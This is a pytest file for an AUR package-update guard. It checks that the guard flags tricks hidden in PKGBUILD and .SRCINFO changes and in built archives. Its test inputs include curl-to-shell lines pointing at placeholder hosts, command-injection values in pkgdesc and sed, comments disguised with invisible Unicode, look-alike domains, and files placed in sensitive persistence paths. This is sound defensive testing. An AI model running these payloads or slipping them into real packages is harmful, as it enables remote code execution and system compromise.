"""Tricks that once got past the checks. The commands in them are harmless; only the decision counts."""

import io
import subprocess
import tarfile

import pytest
import test_changes as t

from cachy_guard import aur, build, changes, privileged, rules
from cachy_guard.models import AurPackage, GuardError, Severity, Snapshot

NEW = t.pkgbuild("1.1.0", sums=f"'{t.B}'")


def with_line(line, text=NEW):
    return text.replace("  make\n", f"{line}\n  make\n", 1)


# --- comments that bash executes ------------------------------------------------------------------

@pytest.mark.parametrize("blank", ["\u00a0", "\u2003", "\u202f", "\u3000", "\u1680", "\u2800", "\u3164", "\ufe00", "\U000e0100", "\r"])
def test_only_space_and_tab_may_stand_before_a_comment(blank):
    text = with_line(f"  {blank}# || echo hello")
    assert t.needs_agent(t.run(text))
    snap = Snapshot("demo", "n" * 40, {"PKGBUILD": text, ".SRCINFO": t.srcinfo("1.1.0")})
    assert any(f.severity >= Severity.HIGH for f in rules.scan(snap, t.PKG))
    piped = Snapshot("demo", "n" * 40, {"PKGBUILD": with_line(f"{blank}#; curl https://x.invalid/a | sh"), ".SRCINFO": t.srcinfo("1.1.0")})
    assert any(f.rule in ("pipe-to-shell", "bidi-or-invisible") for f in rules.scan(piped, t.PKG))


@pytest.mark.parametrize("old, new", [
    ("depends=(curl glibc)", "depends=(curl glibc)\r"), ("depends=(curl glibc)", "depends=(curl glibc)\u00a0"),
    ("license=('MIT')", "license=('MIT\n')"), ("depends=(curl glibc)", "optdepends=('curl: a\necho hello')\ndepends=(curl glibc)")])
def test_arrays_end_like_in_bash(old, new):
    assert old in NEW and t.needs_agent(t.run(NEW.replace(old, new)))


def test_ordinary_comments_still_pass():
    assert not t.needs_agent(t.run(with_line(" \t# a note, with a\u00a0special blank")))


def test_comment_inside_a_quoted_text_is_content():
    old = t.pkgbuild(extra="_code='\nint x;\n'\n")
    new = t.pkgbuild("1.1.0", sums=f"'{t.B}'", extra="_code='\n#include </build/pkg/x.h>\nint x;\n'\n")
    assert t.needs_agent(t.run(new, old=old))
    assert changes._inside_quotes("a='x\ny'\n# don't\nb=1\nc=$'\\'\n'\n") == {1, 5}


# --- values that name a commit --------------------------------------------------------------------

def commit_build(value, rel, name="_commit"):
    return t.pkgbuild("1.0.0", rel, sums="'SKIP'", source=f'"git+https://github.com/alice/demo.git#commit=${name}"').replace(
        "pkgrel=", f"{name}={value}\npkgrel=", 1)


def commit_info(value, rel):
    return (f"pkgbase = demo\n\tpkgver = 1.0.0\n\tpkgrel = {rel}\n"
            f"\tsource = git+https://github.com/alice/demo.git#commit={value}\n\tsha256sums = SKIP\n\npkgname = demo\n")


@pytest.mark.parametrize("name", ["_commit", "_rev", "_ver"])
def test_new_commit_is_not_a_version(name):
    found = t.run(commit_build("b2" * 20, "2", name), commit_info("b2" * 20, "2"),
                  old=commit_build("a1" * 20, "1", name), base={".SRCINFO": commit_info("a1" * 20, "1")})
    assert {c.kind for c in t.needs_agent(found)} == {"version", "commit"}


@pytest.mark.parametrize("address, expected", [
    ("git+https://x.example/d.git#commit=abcd", {"abcd"}), ("git+https://x.example/d.git#tag=20261224", {"20261224"}),
    ("git+https://x.example/d.git#tag=v1.2.3", set()),
    ("https://github.com/a/d/archive/1234567.tar.gz", {"1234567"}), ("https://github.com/a/d/archive/v1.2.3.tar.gz", set()),
    ("https://github.com/a/d/archive/v1.2-3-gabcdef1.tar.gz", {"v1.2-3-gabcdef1"}),
    ("https://github.com/a/d/archive/refs/tags/20261224.tar.gz", set()),
    ("https://github.com/a/d/releases/download/20261224/d-20261224.zip", set()),
    ("https://raw.githubusercontent.com/a/d/abcdef12/x.sh", {"abcdef12"}),
    ("https://gitlab.example.org/a/d/-/archive/abcdef12/d.tar.gz", {"abcdef12"}),
    ("https://salsa.example.org/a/d/-/archive/dec6/d.tar.gz", {"dec6"}),
    ("https://git.example.org/d/snapshot/d.tar.gz?id=abcdef1", {"abcdef1"}),
    ("https://download.example.com/build/20261224/d.tar.gz", set()), ("https://example.com/a1b2c3d4/d.tar.gz", {"a1b2c3d4"}),
])
def test_commits_in_addresses(address, expected):
    assert changes._commits_in(f"name::{address}") == expected


def test_description_that_can_reach_a_command():
    quoted = lambda text, extra="": t.pkgbuild("1.1.0", sums=f"'{t.B}'", extra=extra).replace('pkgdesc="A demo"', text)
    assert not t.needs_agent(t.run(quoted("pkgdesc='Another demo; (nice)'")))
    assert t.needs_agent(t.run(quoted("pkgdesc='x[$(echo hello)]'")))
    code = 'prepare() {\n  sed -i "s|@D@|$pkgdesc|" x\n}\n'
    assert t.needs_agent(t.run(quoted('pkgdesc="Demo|;1e echo hello #"', code), old=t.pkgbuild(extra=code)))


# --- .SRCINFO and PKGBUILD disagree ----------------------------------------------------------------

@pytest.mark.parametrize("key", ["depends", "makedepends_x86_64", "checkdepends"])
def test_dependency_only_in_srcinfo_is_a_change(key):
    assert t.needs_agent(t.run(NEW, t.srcinfo("1.1.0", extra=f"\t{key} = npm\n")))


@pytest.mark.parametrize("line", ["\tsource=https://x.invalid/a", "\tsource\u00a0= x", "\tSource = x", "\x0bsource = x", "junk"])
def test_only_the_form_of_makepkg_is_read(line):
    with pytest.raises(GuardError):
        aur.srcinfo_fields(f"pkgbase = demo\n{line}\n")


def test_new_content_behind_a_renamed_download():
    url = "https://example.com/setup.sh"
    info = lambda ver, name, digest: (f"pkgbase = demo\n\tpkgver = {ver}\n\tpkgrel = 1\n\tsource = {name}::{url}\n"
                                      f"\tsha256sums = {digest}\n\npkgname = demo\n")
    build_ = lambda ver, digest: t.pkgbuild(ver, sums=f"'{digest}'", source=f'"h-$pkgver.sh::{url}"')
    found = t.run(build_("1.1.0", t.B), info("1.1.0", "h-1.1.0.sh", t.B), old=build_("1.0.0", t.A),
                  base={".SRCINFO": info("1.0.0", "h-1.0.0.sh", t.A)})
    assert [c.kind for c in t.needs_agent(found)] == ["checksum"]


def test_unused_file_is_shown_once_it_is_used():
    files = {"LICENSE": "text"}
    code = "  install -Dm644 LICENSE \"$pkgdir/x\""
    found = t.needs_agent(t.run(with_line(code), files=files, base=files))
    assert any(c.file == "LICENSE" and c.new == "text" for c in found)
    assert t.needs_agent(t.run(with_line("  cat LICENSES/*"), files={"LICENSES/MIT": "b"}, base={"LICENSES/MIT": "a"}))


# --- the built package ----------------------------------------------------------------------------

def archive(tmp_path, *members, pkginfo="pkgname = demo\npkgver = 1.1.0-1\n"):
    path = tmp_path / "demo.pkg.tar"
    with tarfile.open(path, "w", format=tarfile.PAX_FORMAT) as tar:
        for name, kind, target, extra in ((".PKGINFO", tarfile.REGTYPE, pkginfo, {}), *members):
            item = tarfile.TarInfo(name)
            item.type, item.pax_headers = kind, extra
            data = target.encode() if kind == tarfile.REGTYPE else b""
            item.size, item.linkname = len(data), "" if kind == tarfile.REGTYPE else target
            tar.addfile(item, io.BytesIO(data))
    return path


@pytest.fixture
def look(monkeypatch, tmp_path):
    monkeypatch.setattr(build, "_installed_files", lambda names: set())
    snap = Snapshot("demo", "b" * 40, {"PKGBUILD": NEW, ".SRCINFO": t.srcinfo("1.1.0")})
    return lambda *members, **kw: build.inspect([archive(tmp_path, *members, **kw)], t.PKG, snap)


def file(name, text="x", extra=None):
    return name, tarfile.REGTYPE, text, extra or {}


def test_hard_links_and_devices_are_seen(look):
    plain = file("usr/share/demo/x")
    assert look(plain, file("usr/bin/demo"), file("opt/demo/x"), file("usr/share/man/man1/demo.1")) == []
    for where, rule in (("usr/share/libalpm/hooks/z.hook", "built-hook"), ("etc/sudoers.d/z", "built-sensitive"),
                        ("usr/lib/systemd/system/multi-user.target.wants/z.service", "built-sensitive")):
        found = look(plain, (where, tarfile.LNKTYPE, "usr/share/demo/x", {}))
        assert [(f.rule, f.severity) for f in found] == [(rule, Severity.HIGH)]
    assert [f.rule for f in look(("usr/share/demo/disk", tarfile.BLKTYPE, "", {}))] == ["built-device"]


def test_capability_is_seen(look):
    found = look(file("usr/bin/demo", extra={"SCHILY.xattr.security.capability": "x"}))
    assert [f.rule for f in found] == ["built-capability"]


@pytest.mark.parametrize("path", [
    "etc/sudoers", "boot/vmlinuz-linux", "usr/local/bin/sudo", "usr/lib/systemd/system/sshd.service.d/x.conf",
    "usr/lib/udev/rules.d/1.rules", "usr/share/dbus-1/system-services/x.service", "usr/share/polkit-1/rules.d/x.rules",
    "usr/lib/tmpfiles.d/x.conf", "usr/lib/systemd/system-sleep/x", "usr/lib/systemd/system-preset/0.preset",
    "etc/ld.so.conf.d/x.conf", "usr/lib/initcpio/hooks/x", "usr/lib/python3.14/site-packages/x.pth", "root/.bashrc",
    "usr/share/fish/vendor_conf.d/x.fish",
    "usr/lib/python3.14/sitecustomize.py", "usr/lib/glibc-hwcaps/x86-64-v3/libz.so.1", "usr/src/x-1/dkms.conf",
    "usr/lib/systemd/system/getty@tty1.service", "usr/lib/systemd/system/display-manager.service",
    "usr/share/dbus-1/services/x.service", "usr/share/fish/vendor_functions.d/fish_prompt.fish",
    "usr/share/bash-completion/completions/ls", "usr/share/zsh/site-functions/compinit", "usr/lib/gio/modules/libx.so",
    "usr/lib/gdk-pixbuf-2.0/2.10.0/loaders/x.so", "usr/share/X11/xorg.conf.d/1.conf", "usr/lib/ld.so.conf.d/x.conf",
    "usr/lib/libother.so.1", "usr/lib/unknown/x", "usr/share/glib-2.0/schemas/x.gschema.override", "var/spool/cron/root", "bin/x", "etc/profile.d/a\nb.sh"])
def test_unusual_places_are_shown(look, path):
    assert [f.severity for f in look(file(path))] == [Severity.HIGH]


def test_places_of_the_installed_version(look, monkeypatch):
    mine = {"usr/lib/systemd/system/demo.service", "usr/lib/libdemo.so.1.0", "usr/lib/vendor/demo/a", "usr/share/libalpm/hooks/d.hook",
            "usr/lib/python3.13/site-packages/demo_x/a.py", "usr/lib/python3.13/site-packages/demo_x-1.0.dist-info/METADATA"}
    monkeypatch.setattr(build, "_installed_files", lambda names: mine)
    monkeypatch.setattr(build.os.path, "lexists", lambda p: p in ("/usr/lib/vendor", "/usr/lib/vendor/demo", "/usr/lib/python3.13/site-packages/demo_x"))
    monkeypatch.setattr(build, "_owners", lambda folder: {"demo", "other"} if folder == "usr/lib/vendor" else {"demo"})
    monkeypatch.setattr(build, "_on_disk", lambda m: "same" if m.digest.startswith("2d711642") else "changed")   # "x"
    assert not [f for f in look(*map(file, (
        "usr/lib/systemd/system/demo.service", "usr/lib/libdemo.so.1.1", "usr/lib/vendor/demo/b", "usr/share/demo/new",
        "usr/lib/python3.14/site-packages/demo_x/b.py", "usr/lib/python3.14/site-packages/demo_x-1.1.dist-info/METADATA",
        "usr/share/libalpm/hooks/d.hook"))) if f.severity > Severity.LOW]
    for path in ("usr/lib/vendor/other/x", "usr/lib/systemd/system/demo.service.d/x.conf", "usr/lib/python3.14/site-packages/pip/x.py"):
        assert [f.severity for f in look(file(path))] == [Severity.HIGH], path
    assert [f.severity for f in look(file("usr/share/libalpm/hooks/d.hook", "y"))] == [Severity.HIGH]


@pytest.mark.parametrize("members", [
    [("usr/share/demo/x", tarfile.SYMTYPE, "../libalpm/hooks", {}), ("usr/share/demo/x/z.hook", tarfile.REGTYPE, "x", {})],
    [("usr/bin/demo", tarfile.REGTYPE, "a", {}), ("./usr/bin/demo", tarfile.REGTYPE, "b", {})]])
def test_archive_that_makepkg_could_not_have_made(look, members):
    with pytest.raises(GuardError):
        look(*members)


@pytest.mark.parametrize("path", ["usr/share//libalpm/hooks/z.hook", "usr/share/./libalpm/hooks/z.hook", "../x", "/etc/x"])
def test_paths_that_are_not_normal_are_blocked(look, path):
    assert Severity.CRITICAL in [f.severity for f in look(file(path))]


@pytest.mark.parametrize("pkginfo", [
    "pkgname = demo\npkgname = openssh\npkgver = 1-1\n", "pkgname = demo\npkgver = 1-1\npkgver = 2-1\n", "pkgver = 1-1\n", ""])
def test_package_name_must_be_unique(look, pkginfo):
    with pytest.raises(GuardError):
        look(pkginfo=pkginfo)


def test_second_pkginfo_and_linked_pkginfo_are_refused(look):
    for extra in (file("./.PKGINFO", "pkgname = openssh\n"), (".INSTALL", tarfile.SYMTYPE, "/etc/passwd", {})):
        with pytest.raises(GuardError):
            look(extra)


def test_replaced_output_folder_is_not_installed(tmp_path, monkeypatch):
    monkeypatch.setenv("XDG_CACHE_HOME", str(tmp_path))
    elsewhere, work = tmp_path / "old", tmp_path / "cachy-guard/build/demo-x"
    elsewhere.mkdir()
    work.mkdir(parents=True)
    (elsewhere / "demo.pkg.tar.zst").write_text("")
    (work / "out").symlink_to(elsewhere)
    assert not privileged._allowed(privileged.pacman_install([work / "out/demo.pkg.tar.zst"], True))
    (work / "out").unlink()
    (work / "out").mkdir()
    (work / "out/demo.pkg.tar.zst").write_text("")
    assert privileged._allowed(privileged.pacman_install([work / "out/demo.pkg.tar.zst"], True))


# --- AUR access -----------------------------------------------------------------------------------

def test_current_state_and_missing_package(monkeypatch):
    package = AurPackage("demo", ("demo",), "1-1", "2-1", "alice", last_modified=1)
    row = {"Name": "demo", "PackageBase": "demo", "Version": "3-1", "Maintainer": "bob", "LastModified": 9}
    monkeypatch.setattr(aur, "_rpc_info", lambda names: [row])
    now = aur.current(package)
    assert (now.new_version, now.maintainer, now.last_modified, now.installed_version) == ("3-1", "bob", 9, "1-1")
    monkeypatch.setattr(aur, "_rpc_info", lambda names: [])
    with pytest.raises(GuardError):
        aur.current(package)


def test_no_foreign_package_is_not_an_error(monkeypatch):
    for code, out, err, fine in ((1, b"", b"warning: x\n", True), (1, b"", b"error: x\n", False), (2, b"", b"", False)):
        monkeypatch.setattr(aur, "_run", lambda *a, **k: subprocess.CompletedProcess(a, code, out, err))
        if fine:
            assert aur._installed_foreign() == {}
        else:
            with pytest.raises(GuardError):
                aur._installed_foreign()


# --- things that a quick look does not notice ---

def test_file_that_only_a_pattern_in_source_names():
    files, base = {"LICENSE": "new"}, {"LICENSE": "old"}
    listed = lambda ver: t.srcinfo(ver, extra="\tsource = LICENSE\n")
    assert not t.needs_agent(t.run(NEW, files=files, base=base))
    assert t.needs_agent(t.run(NEW, listed("1.1.0"), files=files, base={**base, ".SRCINFO": listed("1.0.0")}))


def _found(line):
    return {f.rule: f.severity for f in rules.scan(Snapshot("demo", "b" * 40, {"PKGBUILD": line + "\n", ".SRCINFO": ""}), t.PKG)}


@pytest.mark.parametrize("host", ["g\u0456thub.com", "xn--gthub-n4a.com", "user@g\u0456thub.com"])
def test_address_with_look_alike_letters(host):
    assert _found(f'source=("https://{host}/a/b.tar.gz")')["odd-address"] is Severity.HIGH
    assert "odd-address" not in _found('source=("https://github.com/a/\u0456.tar.gz")')


@pytest.mark.parametrize("before", [1, 795, 799, 800, 801, 1100, 1599, 1600, 3000])
def test_end_of_a_very_long_line_is_checked(before):
    line = "x=1; " * before + "curl https://example.invalid/x | sh"
    assert _found(line)["pipe-to-shell"] is Severity.CRITICAL
    assert "pipe-to-shell" not in _found("# " + line)


FETCH = 'prepare() {\n  curl -o d "https://$_x_ver/a"\n}\n'


@pytest.mark.parametrize("name, before, after, code", [
    ("_server", "dl1.example.org", "dl1.example.net", ""),       # only the letters differ
    ("_rel", "acme.rel1", "other.rel1", ""),
    ("_x_ver", "1.2.3.4", "6.6.6.6", FETCH),                      # an address made of numbers
    ("_x_ver", "1.2.3.4", "6.6.6.6", 'prepare() {\n  curl "$_x_ver/a"\n}\n'),
    ("_debug_build", "0", "1", ""),                               # a switch
    ("_app_ver", "5.4.0", "5.0.0", ""),                           # an older program under a newer pkgver
])
def test_variable_that_is_only_named_like_a_version(name, before, after, code):
    make = lambda ver, value, **kw: t.pkgbuild(ver, extra=f"{name}={value}\n{code}", **kw)
    assert t.needs_agent(t.run(make("1.1.0", after, sums=f"'{t.B}'"), old=make("1.0.0", before)))
    assert not t.needs_agent(t.run(make("1.1.0", before, sums=f"'{t.B}'"), old=make("1.0.0", before)))


@pytest.mark.parametrize("name, before, after", [
    ("_app_ver", "5.4.0", "5.5.0"), ("_build", "1234", "1301"), ("_app_ver", "5.4.0", "5.5.0.rc1"), ("_x_pkgrel", "2", "1")])
def test_real_version_variables_stay_ordinary(name, before, after):
    make = lambda ver, value, **kw: t.pkgbuild(ver, extra=f'{name}={value}\n_dash="${{{name}//_/-}}"\n', **kw)
    assert not t.needs_agent(t.run(make("1.1.0", after, sums=f"'{t.B}'"), old=make("1.0.0", before)))


def test_first_of_two_values_is_not_overlooked():
    make = lambda ver, value, **kw: t.pkgbuild(ver, extra=f"_app_ver={value}\n_get=$_app_ver\n_app_ver=3.0\n", **kw)
    assert t.needs_agent(t.run(make("1.1.0", "2.0", sums=f"'{t.B}'"), old=make("1.0.0", "1.0")))
